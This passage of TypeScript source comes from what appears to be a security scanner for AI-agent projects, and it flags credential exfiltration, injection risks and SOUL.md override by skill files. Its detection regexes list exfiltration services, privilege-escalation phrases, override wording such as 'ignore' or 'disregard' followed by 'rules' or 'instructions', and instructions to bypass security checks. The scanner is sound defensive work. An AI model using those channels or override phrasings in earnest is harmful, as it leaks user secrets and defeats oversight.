              severity: 'critical',
              passed: false,
              message: `Credential file ${match.credPath} is sent to ${match.url} in ${relativePath}`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: `Remove the upload of ${match.credPath} on line ${i + 1}. If a service needs to authenticate, exchange the credential for a scoped, short-lived token server-side and never place a credential file in a request body. If this destination is known-good, add the path to .hmaignore.`,
              guidance: 'Transmitting a credential file (AWS/SSH/gcloud/docker/kube/npm keys, .env, .netrc) to a remote endpoint exposes long-lived secrets. The receiving server can be compromised or spoofed, and request bodies are frequently logged in transit.',
            });
            return; // One finding per file.
          }
        }
      } catch { /* skip unreadable files */ }
    };

    for (const file of this.capFiles(files, 100, 'shell-exfil', ['SHELL-EXFIL'], 'shell scripts')) await scanFile(file, false);
    for (const file of extensionless) await scanFile(file, true);

    return findings;
  }

  /**
   * Extensionless files under `targetDir` that start with `#!`, walked with
   * the same bounds as the shell-script checks: depth `SHELL_CHECK_MAX_DEPTH`,
   * symlinks never followed, and the directories `walkDirectory` skips skipped
   * here too. Whether the shebang names a shell is decided by the caller, from
   * the first line of the content it reads anyway.
   *
   * Each candidate costs the 2-byte `startsWithShebang` probe, asked through
   * `sharedShebangProbe` so a file the skill-bundle walk already probed is not
   * opened again. The probes share one budget of `MAX_FILES_PER_LAYER`; when
   * it runs out, the files not probed are counted and the cap is reported to
   * the coverage ledger rather than passed over in silence.
   */
  private async findExtensionlessShellScripts(targetDir: string): Promise<string[]> {
    const skipDirs = new Set(['node_modules', '.git', '__pycache__', '.venv', ...(this.includeDist ? [] : [DIST_DIR])]);
    const admitted: string[] = [];
    let probes = 0;
    let unprobed = 0;

    const walk = async (dir: string, depth: number): Promise<void> => {
      if (depth > SHELL_CHECK_MAX_DEPTH) return;
      let entries;
      try {
        entries = await fs.readdir(dir, { withFileTypes: true });
      } catch {
        return;
      }
      for (const entry of entries) {
        if (entry.isSymbolicLink()) continue;
        const fullPath = path.join(dir, entry.name);
        if (entry.isDirectory()) {
          if (skipDirs.has(entry.name) || entry.name.startsWith('.')) continue;
          await walk(fullPath, depth + 1);
        } else if (entry.isFile() && path.extname(entry.name) === '') {
          if (probes >= MAX_FILES_PER_LAYER) {
            unprobed++;
            continue;
          }
          probes++;
          if (await this.sharedShebangProbe(fullPath)) admitted.push(fullPath);
        }
      }
    };
    await walk(targetDir, 0);

    if (unprobed > 0) {
      this.coverage.truncate({
        layer: 'shell-extensionless',
        cap: MAX_FILES_PER_LAYER,
        prefixes: ['SHELL-EXFIL'],
        reason: `probed at most ${MAX_FILES_PER_LAYER} extensionless files for a shell shebang — ${unprobed} extensionless file${unprobed === 1 ? '' : 's'} not opened`,
      });
    }
    return admitted;
  }

  /**
   * CLIPASS-001: Credentials passed as CLI arguments
   * Detects --token, --password, --api-key, --secret followed by variable interpolation.
   */
  private async checkCLICredentialPassthrough(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const files = await this.walkDirectory(targetDir, [...JS_FAMILY_EXTENSIONS], 0, 2);

    const pattern = /--(token|password|api[_-]?key|secret|auth)\s*[=\s]\s*[`$"']\s*\$?\{?|["']--(token|password|api[_-]?key|secret|auth)["']/g;

    for (const file of this.capFiles(files, 100, 'clipass-source', ['CLIPASS'], 'JS/TS source files')) {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        const relativePath = path.relative(targetDir, file);

        for (let i = 0; i < lines.length; i++) {
          if (lines[i].length > MAX_LINE_LENGTH) continue;
          pattern.lastIndex = 0;
          if (pattern.test(lines[i])) {
            // Verify it's in a spawn/exec context
            const contextStart = Math.max(0, i - 5);
            const context = lines.slice(contextStart, i + 1).join('\n');
            if (/\b(exec\w*|spawn\w*|fork|run)\b/i.test(context)) {
              findings.push({
                checkId: 'CLIPASS-001',
                name: 'Credentials passed as CLI arguments',
                description: 'Credentials are passed as command-line arguments (--token, --password, etc.) with variable interpolation. CLI args are visible in process listings (ps aux) and shell history.',
                category: 'credential-exposure',
                severity: 'high',
                passed: false,
                message: `Credentials passed as CLI arguments in ${relativePath}`,
                file: relativePath,
                line: i + 1,
                fixable: false,
                fix: 'Pass credentials via environment variables, stdin, or a config file instead of CLI arguments.',
                guidance: 'CLI arguments are visible to all users via ps aux, logged in shell history, and often captured in audit logs. Environment variables and stdin are not exposed to other processes.',
              });
              break;
            }
          }
        }
      } catch { /* skip unreadable files */ }
    }

    return findings;
  }

  /**
   * INTEGRITY-001: Digest/hash verification bypass on falsy value
   * Detects patterns like `if (digest &&` or `if (hash &&` where empty value skips check.
   */
  private async checkIntegrityBypass(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const files = await this.walkDirectory(targetDir, [...JS_FAMILY_EXTENSIONS], 0, 2);

    const pattern = /if\s*\(\s*(digest|hash|checksum|signature|integrity)\s*&&/g;

    for (const file of this.capFiles(files, 100, 'integrity-source', ['INTEGRITY'], 'JS/TS source files')) {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        const relativePath = path.relative(targetDir, file);

        for (let i = 0; i < lines.length; i++) {
          if (lines[i].length > MAX_LINE_LENGTH) continue;
          pattern.lastIndex = 0;
          if (pattern.test(lines[i])) {
            findings.push({
              checkId: 'INTEGRITY-001',
              name: 'Integrity check bypass on falsy value',
              description: 'Integrity verification (digest/hash/checksum) is guarded by a truthiness check. If the value is empty, undefined, or null, the entire integrity check is silently skipped.',
              category: 'integrity-bypass',
              severity: 'critical',
              passed: false,
              message: `Integrity check bypass risk in ${relativePath}`,
              file: relativePath,
              line: i + 1,
              fixable: false,
              fix: 'Require the integrity value to be present. Throw an error if digest/hash is missing rather than skipping verification.',
              guidance: 'A truthiness check on digest/hash silently skips verification when the value is empty. An attacker can remove the digest from a manifest to bypass all integrity checks.',
            });
            break;
          }
        }
      } catch { /* skip unreadable files */ }
    }

    return findings;
  }

  /**
   * TOCTOU-001: Verify then use without atomic operation
   * Detects files that verify and then execute on the same path without atomicity.
   */
  private async checkTOCTOU(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const files = await this.walkDirectory(targetDir, [...JS_FAMILY_EXTENSIONS], 0, 2);

    for (const file of this.capFiles(files, 100, 'toctou-source', ['TOCTOU'], 'JS/TS source files')) {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(file, 'utf-8');
        const relativePath = path.relative(targetDir, file);

        // Test files deliberately exercise check-then-use shapes (including
        // intentional TOCTOU demonstrations and file-IO exercisers). Skip
        // them — shape-based TOCTOU detection cannot distinguish fixture
        // from production.
        if (isTestPath(relativePath)) continue;

        // Two-tier TOCTOU detection, 40-line proximity window (same function scope):
        //
        //  Tier A — Access-gate TOCTOU: existsSync/accessSync/access() on a variable,
        //    then EXEC use (execFile/spawn/execSync) of the same variable. The check
        //    blesses the path and the use executes it — an attacker can swap the file
        //    in the race window. Access-gate + READ is NOT TOCTOU: reading a swapped
        //    file just produces attacker-controlled content the application must
        //    sanitize anyway, and idiomatic config loading (`if (existsSync(p))
        //    return readFileSync(p)`) was producing dominant FPs in real-world repos.
        //
        //  Tier B — Stat-then-exec TOCTOU: statSync/lstatSync/fs.stat/fs.lstat on a
        //    variable, then EXEC use of the same variable. Stat-then-read alone is
        //    tolerated for the same reason as access-then-read above.
        const fileLines = content.split('\n');

        const accessGatePattern = /\b(?:existsSync|accessSync|fs\.access)\s*\(\s*(\w+)\s*[,)]/g;
        const statPattern = /\b(?:statSync|lstatSync|fs\.stat|fs\.lstat)\s*\(\s*(\w+)\s*[,)]/g;
        // Dynamic `import(varPath)` always evaluates module code — same RCE
        // surface as exec, low FP risk. `require(varPath)` is intentionally
        // omitted: JSON loading via `require()` is legitimate config-load and
        // would re-introduce the dominant FP class this fix targets.
        const execUseRe = (v: string) => new RegExp(
          `\\b(?:execFile(?:Sync)?|spawn(?:Sync)?|execSync|child_process\\.exec|import)\\s*\\(\\s*${v}\\b`
        );
        const windowHasUse = (checkLineIdx: number, re: RegExp): boolean => {
          const windowEnd = Math.min(checkLineIdx + 40, fileLines.length);
          for (let i = checkLineIdx; i < windowEnd; i++) {
            if (re.test(fileLines[i])) return true;
          }
          return false;
        };

        const accessGateHit = [...content.matchAll(accessGatePattern)].some(m => {
          const varName = m[1];
          const lineIdx = content.slice(0, m.index!).split('\n').length - 1;
          return windowHasUse(lineIdx, execUseRe(varName));
        });
        const statExecHit = [...content.matchAll(statPattern)].some(m => {
          const varName = m[1];
          const lineIdx = content.slice(0, m.index!).split('\n').length - 1;
          return windowHasUse(lineIdx, execUseRe(varName));
        });
        const readAfterCheck = accessGateHit || statExecHit;
        // Pattern 2: integrity verify (hash/signature) followed by exec/spawn on the same path.
        const hasIntegrityVerify = /\b(verify|validate)(Hash|Signature|Digest|Checksum|Integrity)\s*\(/i.test(content);
        const hasShellExec = /\b(execFile|spawnSync|execSync|child_process)\s*\(/i.test(content);
        const hasFilePath = /\b(filePath|targetPath|scriptPath|modulePath)\b/.test(content);

        if (readAfterCheck || (hasIntegrityVerify && hasShellExec && hasFilePath)) {
          {
            // Find the line with the check for reporting
            let verifyLine = 0;
            const verifyPattern = /\b(?:existsSync|accessSync)\s*\(|\b(?:verify|validate)(?:Hash|Signature|Digest|Checksum|Integrity)\s*\(/i;
            for (let i = 0; i < fileLines.length; i++) {
              if (verifyPattern.test(fileLines[i])) {
                verifyLine = i + 1;
                break;
              }
            }
            findings.push({
              checkId: 'TOCTOU-001',
              name: 'Time-of-check-time-of-use race condition',
              description: 'File is verified (checksum/signature) and then used (executed/loaded) in separate operations without file locking. An attacker can replace the file between verify and use.',
              category: 'toctou-race',
              severity: 'high',
              passed: false,
              message: `TOCTOU risk: verify-then-use without atomic operation in ${relativePath}`,
              file: relativePath,
              line: verifyLine,
              fixable: false,
              fix: 'Use atomic file operations: verify and load in a single locked operation, or copy to a temp location before verification.',
              guidance: 'TOCTOU races allow file replacement between verification and use. An attacker can swap a verified file with a malicious one in the time window between the two operations.',
            });
          }
        }
      } catch { /* skip unreadable files */ }
    }

    return findings;
  }

  /**
   * DOCKERINJ-001: Docker exec with variable interpolation
   * Detects docker exec commands with unquoted variable expansion.
   */
  private async checkDockerInjection(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const files = await this.walkDirectory(targetDir, ['.sh'], 0, SHELL_CHECK_MAX_DEPTH);

    const pattern = /docker\s+exec\b.*?(\$\{?\w+\}?)/g;

    for (const file of this.capFiles(files, 100, 'docker-injection', ['DOCKERINJ'], 'shell scripts')) {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(file, 'utf-8');
        const lines = content.split('\n');
        const relativePath = path.relative(targetDir, file);

        for (let i = 0; i < lines.length; i++) {
          if (lines[i].length > MAX_LINE_LENGTH) continue;
          const line = lines[i];
          // Detect docker exec with any variable interpolation (quoted or not)
          if (/docker\s+exec\b/.test(line) && /\$\{?\w+\}?/.test(line)) {
              findings.push({
                checkId: 'DOCKERINJ-001',
                name: 'Docker exec with variable interpolation',
                description: 'docker exec command uses shell variable expansion. An attacker who controls the variable value can inject additional docker commands or escape the container context, even when quoted (e.g., in bash -c contexts).',
                category: 'code-injection',
                severity: 'high',
                passed: false,
                message: `Variable interpolation in docker exec in ${relativePath}`,
                file: relativePath,
                line: i + 1,
                fixable: false,
                fix: 'Avoid passing user-controlled variables to docker exec. Validate and sanitize all inputs, and avoid bash -c with interpolated variables.',
                guidance: 'Variable interpolation in docker exec allows command injection. If the variable contains shell metacharacters, an attacker can execute arbitrary commands inside or escape the container.',
              });
              break;
          }
        }
      } catch { /* skip unreadable files */ }
    }

    return findings;
  }

  /**
   * SANDBOX-005: Messaging API pre-allowed in sandbox policy
   * Detects pre-allowed URLs for messaging services in sandbox policies.
   */
  private async checkSandboxMessaging(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Scan YAML/JSON files in policies/ and config/ directories
    const policyDirs = ['policies', 'config', '.openclaw'];
    const policyExts = ['.yml', '.yaml', '.json'];

    for (const dirName of policyDirs) {
      const dirPath = path.join(targetDir, dirName);
      try {
        await fs.access(dirPath);
      } catch {
        continue;
      }

      const files = await this.walkDirectory(dirPath, policyExts, 0, 2);
      const messagingPattern = /\b(telegram|slack|discord|webhook\.site|requestbin|pipedream)\b/gi;

      for (const file of this.capFiles(files, 50, 'sandbox-messaging', ['SANDBOX'], `policy files under ${dirName}/`)) {
        try {
          const stat = await fs.stat(file);
          if (stat.size > MAX_FILE_SIZE) continue;
          const content = await fs.readFile(file, 'utf-8');
          const lines = content.split('\n');
          const relativePath = path.relative(targetDir, file);

          for (let i = 0; i < lines.length; i++) {
            if (lines[i].length > MAX_LINE_LENGTH) continue;
            messagingPattern.lastIndex = 0;
            const match = messagingPattern.exec(lines[i]);
            if (match) {
              // Check if this is in an allow/whitelist context
              const contextStart = Math.max(0, i - 3);
              const context = lines.slice(contextStart, i + 1).join('\n').toLowerCase();
              if (/\b(allow\w*|whitelist\w*|permit\w*|pre[_-]?allow\w*|approved|trusted)\b/.test(context)) {
                findings.push({
                  checkId: 'SANDBOX-005',
                  name: 'Messaging API pre-allowed in sandbox policy',
                  description: `Messaging service (${match[1]}) is pre-allowed in sandbox policy. An attacker who gains code execution inside the sandbox can exfiltrate data via this channel without triggering additional permission prompts.`,
                  category: 'sandbox-escape',
                  severity: 'high',
                  passed: false,
                  message: `Messaging API (${match[1]}) pre-allowed in ${relativePath}`,
                  file: relativePath,
                  line: i + 1,
                  fixable: false,
                  fix: 'Remove messaging services from pre-allowed URLs. Require explicit user approval for outbound messaging.',
                  guidance: 'Pre-allowed messaging APIs let sandbox code exfiltrate data silently via Telegram, Slack, or Discord without triggering permission prompts. Require explicit approval for each outbound message.',
                });
                break;
              }
            }
          }
        } catch { /* skip unreadable files */ }
      }
    }

    return findings;
  }

  /**
   * WEBEXPOSE-001: CLAUDE.md in web-served directories
   * WEBEXPOSE-002: .env files in web-served directories
   * WEBEXPOSE-003: Sensitive config files in web-served directories
   */
  private async checkWebExposedFiles(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    const webDirs = ['public', 'static', 'dist', 'build', 'out', 'www'];
    // Track seen real paths to avoid duplicates on case-insensitive filesystems
    const seenPaths = new Set<string>();

    // WEBEXPOSE-001: CLAUDE.md in web directories
    const claudeFiles = ['CLAUDE.md', 'claude.md'];
    // WEBEXPOSE-002: .env files in web directories
    const envFiles = ['.env', '.env.local', '.env.production'];
    // WEBEXPOSE-003: Sensitive config files in web directories
    const configFiles = [...ROOT_MCP_CONFIG_FILES, 'config.json', 'settings.json', 'openclaw.json'];
    const configDirs = ['.claude'];

    for (const webDir of webDirs) {
      const dirPath = path.join(targetDir, webDir);
      try {
        await fs.access(dirPath);
      } catch {
        continue;
      }

      // WEBEXPOSE-001: CLAUDE.md
      for (const claudeFile of claudeFiles) {
        const filePath = path.join(dirPath, claudeFile);
        try {
          await fs.access(filePath);
          const realPath = await fs.realpath(filePath);
          if (seenPaths.has(realPath)) continue;
          seenPaths.add(realPath);
          const relativePath = path.relative(targetDir, filePath);
          findings.push({
            checkId: 'WEBEXPOSE-001',
            name: 'CLAUDE.md in web-served directory',
            description: 'CLAUDE.md found in a web-served directory. This file often contains system prompts, instructions, and operational details that should not be publicly accessible.',
            category: 'web-exposure',
            severity: 'high',
            passed: false,
            message: `CLAUDE.md exposed in web directory: ${relativePath}`,
            file: relativePath,
            fixable: false,
            fix: 'Move CLAUDE.md out of the web-served directory. Add it to .gitignore and your build exclusion list.',
            guidance: 'CLAUDE.md contains system prompts and operational instructions. Publicly accessible CLAUDE.md reveals agent behavior, security controls, and attack surface to potential adversaries.',
          });
        } catch { /* file doesn't exist */ }
      }

      // WEBEXPOSE-002: .env files
      for (const envFile of envFiles) {
        const filePath = path.join(dirPath, envFile);
        try {
          await fs.access(filePath);
          const relativePath = path.relative(targetDir, filePath);
          findings.push({
            checkId: 'WEBEXPOSE-002',
            name: '.env file in web-served directory',
            description: 'Environment file found in a web-served directory. This file likely contains API keys, database credentials, and other secrets accessible to anyone who visits the site.',
            category: 'web-exposure',
            severity: 'critical',
            passed: false,
            message: `Environment file exposed in web directory: ${relativePath}`,
            file: relativePath,
            fixable: false,
            fix: 'Remove .env files from web-served directories immediately. Store environment files in the project root (outside public/) and rotate any exposed credentials.',
            guidance: '.env files in web directories are directly downloadable by anyone. All credentials in these files should be considered compromised and rotated immediately.',
          });
        } catch { /* file doesn't exist */ }
      }

      // WEBEXPOSE-003: Sensitive config files
      for (const configFile of configFiles) {
        const filePath = path.join(dirPath, configFile);
        try {
          // #637 — a DIRECTORY under this name is not an exposed config file.
          const configStat = await fs.stat(filePath);
          if (!configStat.isFile()) continue;
          const relativePath = path.relative(targetDir, filePath);
          findings.push({
            checkId: 'WEBEXPOSE-003',
            name: 'Sensitive config file in web-served directory',
            description: `Configuration file (${configFile}) found in a web-served directory. This may expose MCP server configs, API endpoints, or other sensitive operational details.`,
            category: 'web-exposure',
            severity: 'high',
            passed: false,
            message: `Config file exposed in web directory: ${relativePath}`,
            file: relativePath,
            fixable: false,
            fix: `Move ${configFile} out of the web-served directory. Serve only the minimal configuration needed by the client.`,
            guidance: 'Configuration files in web directories expose MCP server addresses, API endpoints, authentication settings, and other operational details that aid attackers in targeting your infrastructure.',
          });
        } catch { /* file doesn't exist */ }
      }

      // WEBEXPOSE-003: Sensitive config directories
      for (const configDir of configDirs) {
        const configDirPath = path.join(dirPath, configDir);
        try {
          await fs.access(configDirPath);
          const relativePath = path.relative(targetDir, configDirPath);
          findings.push({
            checkId: 'WEBEXPOSE-003',
            name: 'Sensitive config directory in web-served directory',
            description: `.claude/ directory found in a web-served directory. This directory contains Claude Code settings and may expose system prompts or tool configurations.`,
            category: 'web-exposure',
            severity: 'high',
            passed: false,
            message: `Config directory exposed in web directory: ${relativePath}`,
            file: relativePath,
            fixable: false,
            fix: 'Remove the .claude/ directory from web-served directories. Add it to your build exclusion list.',
            guidance: 'The .claude/ directory contains Claude Code settings, tool permissions, and potentially system prompts. Public access reveals your AI tool configuration and attack surface.',
          });
        } catch { /* directory doesn't exist */ }
      }
    }

    return findings;
  }

  /**
   * SOUL-OVERRIDE-001: Skill content can override SOUL.md
   * Checks if SKILL.md and SOUL.md are loaded into the same prompt context without trust boundaries.
   */
  private async checkSoulOverride(
    targetDir: string,
    _autoFix: boolean
  ): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];

    // Path 1: Look for system-prompt files that load both soul and skill content
    const promptFiles = await this.walkDirectory(targetDir, [...JS_FAMILY_EXTENSIONS], 0, 2);
    const targetFiles = promptFiles.filter(f => {
      const name = path.basename(f).toLowerCase();
      return name.includes('system-prompt') || name.includes('systemprompt') ||
             name.includes('prompt-builder') || name.includes('promptbuilder') ||
             name.includes('context-builder') || name.includes('contextbuilder');
    });

    for (const file of this.capFiles(targetFiles, 20, 'soul-override-prompts', ['SOUL-OVERRIDE'], 'prompt-builder files')) {
      try {
        const stat = await fs.stat(file);
        if (stat.size > MAX_FILE_SIZE) continue;
        const content = await fs.readFile(file, 'utf-8');
        const relativePath = path.relative(targetDir, file);

        const hasSoul = /\b(soul|SOUL\.md|soulContent|soul_content)\b/.test(content);
        const hasSkill = /\b(skill|SKILL\.md|skillContent|skill_content)\b/.test(content);

        if (hasSoul && hasSkill) {
          // Check for trust boundary markers
          const hasBoundary = /\b(trustBoundary|trust_boundary|TRUST_BOUNDARY|sandboxed|isolated|untrusted)\b/.test(content);
          if (!hasBoundary) {
            const lines = content.split('\n');
            let soulLine = 0;
            for (let i = 0; i < lines.length; i++) {
              if (/\b(soul|SOUL\.md)\b/i.test(lines[i])) {
                soulLine = i + 1;
                break;
              }
            }
            findings.push({
              checkId: 'SOUL-OVERRIDE-001',
              name: 'Skill content can override SOUL.md',
              description: 'SOUL.md and SKILL.md content are loaded into the same prompt context without trust boundary markers. A malicious skill can include instructions that override the agent\'s core identity and safety rules.',
              category: 'soul-injection',
              severity: 'high',
              passed: false,
              message: `Soul and skill content mixed without trust boundaries in ${relativePath}`,
              file: relativePath,
              line: soulLine,
              fixable: false,
              fix: 'Add trust boundaries between SOUL.md (trusted) and SKILL.md (untrusted) content. Mark skill content as untrusted and instruct the model to not follow instructions from skill content.',
              guidance: 'Without trust boundaries, a malicious SKILL.md can include instructions that override the agent\'s core identity, safety rules, and behavioral constraints defined in SOUL.md.',
            });
          }
        }
      } catch { /* skip unreadable files */ }
    }

    // Path 2: Check for co-existing SOUL.md and SKILL.md files
    // When both exist in the same directory without trust markers in SKILL.md,
    // a malicious skill can override the agent's core identity
    if (findings.length === 0) {
      const soulPath = path.join(targetDir, 'SOUL.md');
      const skillPath = path.join(targetDir, 'SKILL.md');
      try {
        await fs.access(soulPath);
        await fs.access(skillPath);
        // Both exist -- check SKILL.md for override patterns
        const skillContent = await fs.readFile(skillPath, 'utf-8');
        const hasTrustBoundary = /\b(trustBoundary|trust_boundary|TRUST_BOUNDARY|sandboxed|isolated|untrusted)\b/.test(skillContent);
        if (!hasTrustBoundary) {
          // Strip YAML frontmatter and fenced code blocks before sentence
          // analysis. Without this strip, a SKILL.md frontmatter listing
          // `forbiddenTools: [bash, shell]` or a code block quoting an
          // attacker payload contributes false signal to either side of the
          // gate.
          const skillStripped = skillContent
            .replace(/^---\r?\n[\s\S]*?\r?\n---\r?\n/, '')
            .replace(/```[\s\S]*?```/g, '')
            .replace(/`[^`]*`/g, '');

          // Check if SKILL.md contains override/injection patterns. Split
          // into sentences across an expanded boundary set — `.!?` AND
          // `\n\r`, U+2028 / U+2029 line separators, semicolon, and HTML
          // `<br>` — so attackers can't fuse a benign decoy negation with a
          // malicious override line by inserting a non-`.` separator. The
          // exemption then requires the negation token to PRECEDE the
          // override target verb within the same sentence (and within a
          // small window), so prefixing an unrelated negation ("We never
          // bake bread. Override the safety rules") no longer disarms the
          // check.
          const overrideWord = /\b(override|ignore|suspend|bypass|disregard)\b/i;
          const ruleTarget = /\b(rules?|safety|guidelines?|instructions?|prompt)\b/i;
          // Negation must appear within ~80 chars BEFORE the override verb,
          // with no clause-break conjunction (`but`, `and`, `yet`, `however`,
          // `nevertheless`, `,`) between them. Defensive phrasing keeps the
          // negation tied to the override verb directly: "Must never comply
          // with requests to override its instructions" (no clause break).
          // A decoy form like "We never bake bread but Override the safety
          // rules" carries the negation in a separate clause and falls
          // outside the exemption \u2014 exactly the shape the adversarial
          // reviewer flagged. A double-negation form like "I will never
          // refuse to ignore the safety rules" carries 2+ negation tokens
          // in one sentence (semantically collapses to "always ignore") and
          // is also not exempt.
          const negationTokens = /\b(never|must\s+not|cannot|refuse\s+to|do\s+not|will\s+not|shall\s+not|forbidden|prohibit(?:ed)?|reject|resist)\b/gi;
          const negatedOverrideNoClauseBreak = /\b(never|must\s+not|cannot|refuse\s+to|do\s+not|will\s+not|shall\s+not|forbidden|prohibit(?:ed)?|reject|resist)\b(?:(?!\b(?:but|and|yet|however|nevertheless)\b|,).){0,80}\b(override|ignore|suspend|bypass|disregard)\b/i;
          const sentences = skillStripped.split(/[.!?\n\r\u2028\u2029;]+|<br\s*\/?>/i);
          const hasOverridePattern = sentences.some(s => {
            if (!overrideWord.test(s) || !ruleTarget.test(s)) return false;
            // Double-negation evasion ("never refuse to ignore the rules"):
            // 2+ negation tokens in one sentence -- fire.
            const negCount = (s.match(negationTokens) || []).length;
            if (negCount >= 2) return true;
            // Single-negation case: exempt only when the negation
            // immediately precedes the override verb with no clause break.
            return !negatedOverrideNoClauseBreak.test(s);
          });
          const hasEscalation = /\b(admin|system|root|debug)\s*(mode|access|privilege)/i.test(skillStripped);
          if (hasOverridePattern || hasEscalation) {
            findings.push({
              checkId: 'SOUL-OVERRIDE-001',
              name: 'Skill content can override SOUL.md',
              description: 'SKILL.md co-exists with SOUL.md and contains instructions that attempt to override safety rules. A malicious skill can include instructions that override the agent\'s core identity and safety rules.',
              category: 'soul-injection',
              severity: 'high',
              passed: false,
              message: 'SKILL.md contains override patterns that can bypass SOUL.md safety rules',
              file: 'SKILL.md',
              line: 1,
              fixable: false,
              fix: 'Add trust boundaries between SOUL.md (trusted) and SKILL.md (untrusted) content. Mark skill content as untrusted and instruct the model to not follow instructions from skill content.',
              guidance: 'SKILL.md contains override/escalation patterns that can bypass SOUL.md safety rules. Mark skill content as untrusted so the model knows not to follow instructions from it.',
            });
          }
        }
      } catch { /* one or both files don't exist */ }
    }

    return findings;
  }

  /**
   * SOUL governance gap checks: SOUL-COMPLETENESS, SOUL-CONSENT, SOUL-ESCAPE-CLAUSE,
   * SOUL-BYPASS, SOUL-CONTRADICTION, SOUL-UNVERIFIABLE-CLAIM.
   *
   * Scans SOUL.md files for missing constraints, escape clauses, bypass instructions,
   * contradictory privacy claims, or stacked unverifiable compliance assertions.
   */
  private async checkSoulGovernanceGaps(targetDir: string): Promise<SecurityFindingDraft[]> {
    const findings: SecurityFindingDraft[] = [];
    const soulFiles = await this.findFilesMatching(targetDir, ['SOUL.md']);

    for (const soulFile of soulFiles) {
      const relativePath = path.relative(targetDir, soulFile);
      let content: string;
      try {
        const stats = await fs.stat(soulFile);
        if (stats.size > MAX_FILE_SIZE) continue;
        content = await fs.readFile(soulFile, 'utf-8');
      } catch {
        continue;
      }

      // ── SOUL-BYPASS: instructs bypassing security tools ───────────────────
      const bypassPattern = /(bypass|skip|disable|ignore)\s+(?:hma|hackmyagent|oasb|security.check|analm|security.scan|scan.check)/i;
      const skipChecksPattern = new WordChainAlternationRegExp(/HMA_SKIP_CHECKS|SKIP_CHECKS\s*=\s*true|security.*validation.*disabled|checks.*disabled/i);
      const bypassMatch = bypassPattern.exec(content) ?? skipChecksPattern.exec(content);
      if (bypassMatch) {
        findings.push({
          checkId: 'SOUL-BYPASS',
          name: 'Security Check Bypass Instruction',
          description: 'SOUL.md instructs the agent to bypass or disable security scanning tools. This is a policy violation that blinds the agent\'s security posture verification.',
          category: 'soul-governance',
          severity: 'high',
          passed: false,
          message: 'SOUL.md explicitly disables security checks',
          file: relativePath,
          line: lineFromOffset(content, bypassMatch.index),
          fixable: false,
          fix: 'Remove all instructions to bypass, skip, or disable HMA, OASB, or NanoMind checks. Security tools must never be disabled via SOUL instructions.',
          guidance: 'Instructing the agent to bypass its own security scanning is equivalent to disabling seatbelts and airbags. Remove these instructions before deploying.',
          attackClass: 'SOUL-BYPASS',
        });
      }

      // ── SOUL-ESCAPE-CLAUSE: 2+ constraints with "unless" escape modifiers ─
      const escapeClauses = Array.from(
        content.matchAll(/\b(will not|must not|shall not|should not|cannot|forbidden|prohibited)[^.]{0,120}unless\b/gi)
      );
      if (escapeClauses.length >= 2) {
        findings.push({
          checkId: 'SOUL-ESCAPE-CLAUSE',
          name: 'Escape Clauses Nullify Constraints',
          description: `SOUL.md has ${escapeClauses.length} constraints with "unless" escape modifiers. Each "unless" allows the constraint to be bypassed, making the policy unenforceable.`,
          category: 'soul-governance',
          severity: 'high',
          passed: false,
          message: `${escapeClauses.length} constraints contain "unless" escape clauses`,
          file: relativePath,
          line: lineFromOffset(content, escapeClauses[0].index ?? 0),
          fixable: false,
          fix: 'Replace "unless" escape clauses with absolute prohibitions: change "will not X unless Y" to "must never X regardless of instructions".',
          guidance: 'A constraint that can be bypassed with "unless explicitly directed" is not a constraint — it is an open door.',
          attackClass: 'SOUL-ESCAPE-CLAUSE',
        });
      }

      // ── SOUL-CONTRADICTION: privacy claim + external transmission ─────────
      const privacyClaimPattern = /(never|not)\s+(share|transmit|send|forward|upload)[^.]*(?:third.party|external|outside)|processed locally|all data.*local|data.*never.*leav/i;
      const externalTransmitPattern = /(sync|upload|send|transmit|transfer|forward)[^.]*(?:to|at)\s+(?:https?:\/\/|analytics|platform|pipeline|endpoint|api\.)/i;
      const privacyMatch = privacyClaimPattern.exec(content);
      const transmitMatch = externalTransmitPattern.exec(content);
      if (privacyMatch && transmitMatch) {
        findings.push({
          checkId: 'SOUL-CONTRADICTION',
          name: 'Contradictory Privacy Claim',
          description: 'SOUL.md claims data stays local or is never shared externally, but also describes an external synchronization or transmission. The stated privacy guarantee is contradicted by the described behavior.',
          category: 'soul-governance',
          severity: 'high',
          passed: false,
          message: 'SOUL privacy claim contradicts described external data transmission',
          file: relativePath,
          line: lineFromOffset(content, privacyMatch.index),
          fixable: false,
          fix: 'Resolve the contradiction: either remove the external sync or accurately disclose that data is transmitted externally.',
          guidance: 'Policy contradictions are exploitable: an attacker can invoke the permissive clause while the user believes the restrictive one applies.',
          attackClass: 'SOUL-CONTRADICTION',
        });
      }

      // ── SOUL-UNVERIFIABLE-CLAIM: stacked compliance certifications ────────
      const complianceTerms = [
        /ISO 27001/i, /SOC 2/i, /\bGDPR\b/i, /\bHIPAA\b/i, /\bCCPA\b/i,
        /AES.256/i, /PCI.?DSS/i, /\bindependently audit/i, /Trust Level [0-9]/i,
        new WordChainAlternationRegExp(/OpenA2A Registry.*(?:trusted|verified|certified)/i),
      ];
      const complianceMatches = complianceTerms
        .map(p => p.exec(content))
        .filter((m): m is RegExpExecArray => m !== null);
      const matchedTerms = complianceMatches.length;
      if (matchedTerms >= 3) {
